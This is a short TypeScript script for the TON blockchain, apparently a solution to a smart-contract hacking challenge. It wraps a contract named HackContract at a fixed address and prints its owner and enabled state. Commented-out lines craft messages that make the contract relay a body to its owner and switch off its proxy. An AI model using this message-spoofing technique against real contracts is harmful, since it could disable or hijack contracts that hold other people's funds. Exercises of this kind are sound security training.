import '@ton/test-utils';
import {
    Address,
    beginCell,
    Contract,
    ContractProvider,
    fromNano,
    SendMode,
    Slice,
    toNano,
    TupleBuilder,
} from '@ton/core';
import { NetworkProvider } from '@ton/blueprint';

export async function run(provider: NetworkProvider) {
    const sender = provider.sender();
    if (!sender.address) throw new Error('Sender address is required');

    const hackAddress = Address.parse('EQAF5wpd3xKzPR8GMhmAJcvyu0UFsyixj2eQpl08R-sHMVSn');
    const hackContract = provider.open(HackContract.fromAddress(hackAddress));


    // const owner = await hackContract.getOwner();
    // const proxyBody = beginCell().storeUint(1, 32).storeUint(0, 1).endCell();
    // const resend = beginCell().storeUint(0, 32).storeAddress(owner).storeRef(proxyBody).endCell();
    // await sender.send({ value: toNano('0.05'), to: hackAddress, body: resend });

    // const turnOfProxy = beginCell().storeUint(1, 32).storeUint(0, 1).endCell();
    // await sender.send({ value: toNano('0.05'), to: hackAddress, body: turnOfProxy });

    // await new Promise(resolve => setTimeout(resolve, 1000));

    console.log('owner', await hackContract.getOwner());
    console.log('enabled', await hackContract.getEnabled());
}

export class HackContract implements Contract {
    static fromAddress(address: Address) {
        return new HackContract(address);
    }

    readonly address: Address;

    private constructor(address: Address) {
        this.address = address;
    }

    async getOwner(provider: ContractProvider) {
        let builder = new TupleBuilder();
        let source = (await provider.get('owner', builder.build())).stack;
        return source.readAddress();
    }

    async getEnabled(provider: ContractProvider) {
        let builder = new TupleBuilder();
        let source = (await provider.get('enabled', builder.build())).stack;
        return source.readBoolean();
    }
}
